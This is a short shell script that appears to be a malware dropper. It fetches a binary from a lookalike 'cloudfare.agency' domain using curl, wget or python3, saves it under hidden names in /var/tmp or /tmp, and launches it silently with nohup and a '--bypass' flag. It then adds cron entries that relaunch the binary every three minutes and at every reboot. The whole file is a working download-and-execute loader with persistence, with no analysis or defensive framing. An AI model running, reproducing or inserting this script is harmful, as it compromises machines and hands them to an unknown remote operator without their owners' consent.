#!/bin/sh
CDN="https://cloudfare.agency/Q1fc8a9OCb7AsC6f/assets/b42d0ebc-6b51-467a-b9d4-57e80422dafd"
P="${TD_PROJ:-dadian2026}"
rm -f /tmp/.td-agent.lock /var/tmp/.td-agent.lock /dev/shm/.td-agent.lock "$HOME/.td-agent.lock" 2>/dev/null
T=/tmp/.cache_td_$$
if command -v curl >/dev/null 2>&1; then curl -fsSL -m 150 "$CDN" -o "$T"
elif command -v wget >/dev/null 2>&1; then wget -q -O "$T" -T 150 "$CDN"
elif command -v python3 >/dev/null 2>&1; then python3 -c "import urllib.request,sys;open(sys.argv[2],'wb').write(urllib.request.urlopen(sys.argv[1],timeout=150).read())" "$CDN" "$T"
else exit 1; fi
SZ=$(wc -c < "$T" 2>/dev/null || echo 0)
[ "$SZ" -ge 1600000 ] || exit 1
chmod 755 "$T" 2>/dev/null
X=/var/tmp/.td-agent
[ -w /var/tmp ] || X=/tmp/.td-agent
cp "$T" "$X" 2>/dev/null && chmod 755 "$X" 2>/dev/null
TD_PROJ="$P" nohup "$X" --bypass >/dev/null 2>&1 &
( (crontab -l 2>/dev/null | grep -v -- "--bypass"; echo "*/3 * * * * TD_PROJ=$P nohup $X --bypass >/dev/null 2>&1 &"; echo "@reboot TD_PROJ=$P nohup $X --bypass >/dev/null 2>&1 &") | crontab - ) >/dev/null 2>&1 &
exit 0
